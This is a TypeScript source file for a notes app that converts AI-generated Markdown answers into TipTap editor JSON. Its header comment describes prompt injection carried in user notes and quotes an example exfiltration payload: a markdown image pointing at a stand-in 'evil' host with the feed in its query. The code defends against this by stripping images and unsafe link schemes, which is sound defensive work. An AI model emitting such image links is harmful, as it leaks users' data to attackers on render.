// Model answer (Markdown) → TipTap JSON.
//
// One converter, two uses: the chat renders answers through the existing
// read-only `TiptapRender`, and "Шифнуть" saves the very same JSON as a note —
// so what you saved is what you saw.
//
// Security, not just formatting. Answers are model output over notes that may
// carry injected instructions, so this is an exfiltration boundary:
//   - NO image nodes, ever. `![alt](https://evil/?q=<feed>)` would leak on
//     render, with no click. An image becomes its alt text.
//   - Links survive only for `http(s):` and `note://`; anything else
//     (`javascript:`, `data:` …) is reduced to its label. Links open on click
//     only, which is how TiptapRender treats them.
//
// Deliberately small: headings, paragraphs, lists (flattened), quotes, fenced
// code, and bold / italic / strike / code / link marks. Anything else stays
// readable as plain text.

type Mark = { type: string; attrs?: Record<string, unknown> };
type Node = { type: string; attrs?: Record<string, unknown>; content?: Node[]; text?: string; marks?: Mark[] };

const SAFE_HREF = /^(https?:\/\/|note:\/\/)[^\s]+$/i;

const INLINE: Array<{ re: RegExp; make: (m: RegExpExecArray, marks: Mark[]) => Node[] }> = [
  // Image first, so its `[alt](url)` tail is never read as a link.
  { re: /!\[([^\]]*)\]\(([^)\s]*)[^)]*\)/, make: (m, marks) => text(m[1] || '[изображение]', marks) },
  {
    re: /\[([^\]]+)\]\(([^)\s]+)\)/,
    make: (m, marks) => SAFE_HREF.test(m[2])
      ? inline(m[1], [...marks, { type: 'link', attrs: { href: m[2] } }])
      : inline(m[1], marks),
  },
  { re: /`([^`]+)`/, make: (m, marks) => text(m[1], [...marks, { type: 'code' }]) },
  { re: /\*\*(.+?)\*\*/, make: (m, marks) => inline(m[1], [...marks, { type: 'bold' }]) },
  { re: /~~(.+?)~~/, make: (m, marks) => inline(m[1], [...marks, { type: 'strike' }]) },
  { re: /\*([^*\s][^*]*)\*/, make: (m, marks) => inline(m[1], [...marks, { type: 'italic' }]) },
];

function text(s: string, marks: Mark[]): Node[] {
  if (!s) return []; // ProseMirror rejects empty text nodes
  return [marks.length ? { type: 'text', text: s, marks } : { type: 'text', text: s }];
}

function inline(s: string, marks: Mark[] = []): Node[] {
  const out: Node[] = [];
  let rest = s;
  while (rest) {
    let best: { m: RegExpExecArray; rule: (typeof INLINE)[number] } | null = null;
    for (const rule of INLINE) {
      const m = rule.re.exec(rest);
      if (m && (!best || m.index < best.m.index)) best = { m, rule };
    }
    if (!best) { out.push(...text(rest, marks)); break; }
    out.push(...text(rest.slice(0, best.m.index), marks));
    out.push(...best.rule.make(best.m, marks));
    rest = rest.slice(best.m.index + best.m[0].length);
  }
  return out;
}

function paragraph(lines: string[]): Node {
  const content: Node[] = [];
  lines.forEach((l, i) => {
    if (i > 0) content.push({ type: 'hardBreak' });
    content.push(...inline(l));
  });
  return content.length ? { type: 'paragraph', content } : { type: 'paragraph' };
}

const BULLET = /^\s*[-*+]\s+(.*)$/;
const ORDERED = /^\s*\d+[.)]\s+(.*)$/;
const HEADING = /^(#{1,6})\s+(.*)$/;
const FENCE = /^\s*```(.*)$/;
const QUOTE = /^\s*>\s?(.*)$/;

export function markdownToTiptap(md: string): Node {
  const lines = md.replace(/\r\n?/g, '\n').split('\n');
  const blocks: Node[] = [];
  let i = 0;
  while (i < lines.length) {
    const line = lines[i];
    if (!line.trim()) { i++; continue; }

    const fence = FENCE.exec(line);
    if (fence) {
      const body: string[] = [];
      i++;
      while (i < lines.length && !FENCE.test(lines[i])) body.push(lines[i++]);
      i++; // closing fence (or EOF)
      const code = body.join('\n');
      blocks.push({
        type: 'codeBlock',
        attrs: { language: fence[1].trim() || null },
        ...(code ? { content: [{ type: 'text', text: code }] } : {}),
      });
      continue;
    }

    const h = HEADING.exec(line);
    if (h) {
      const content = inline(h[2].trim());
      blocks.push({ type: 'heading', attrs: { level: Math.min(h[1].length, 3) }, ...(content.length ? { content } : {}) });
      i++;
      continue;
    }

    if (BULLET.test(line) || ORDERED.test(line)) {
      const ordered = !BULLET.test(line);
      const re = ordered ? ORDERED : BULLET;
      const items: Node[] = [];
      while (i < lines.length && re.test(lines[i])) {
        items.push({ type: 'listItem', content: [paragraph([re.exec(lines[i])![1]])] });
        i++;
      }
      blocks.push({ type: ordered ? 'orderedList' : 'bulletList', content: items });
      continue;
    }

    if (QUOTE.test(line)) {
      const quoted: string[] = [];
      while (i < lines.length && QUOTE.test(lines[i])) quoted.push(QUOTE.exec(lines[i++])![1]);
      blocks.push({ type: 'blockquote', content: [paragraph(quoted.filter(l => l.trim()))] });
      continue;
    }

    const para: string[] = [];
    while (
      i < lines.length && lines[i].trim()
      && !FENCE.test(lines[i]) && !HEADING.test(lines[i])
      && !BULLET.test(lines[i]) && !ORDERED.test(lines[i]) && !QUOTE.test(lines[i])
    ) para.push(lines[i++]);
    blocks.push(paragraph(para));
  }
  return { type: 'doc', content: blocks.length ? blocks : [{ type: 'paragraph' }] };
}
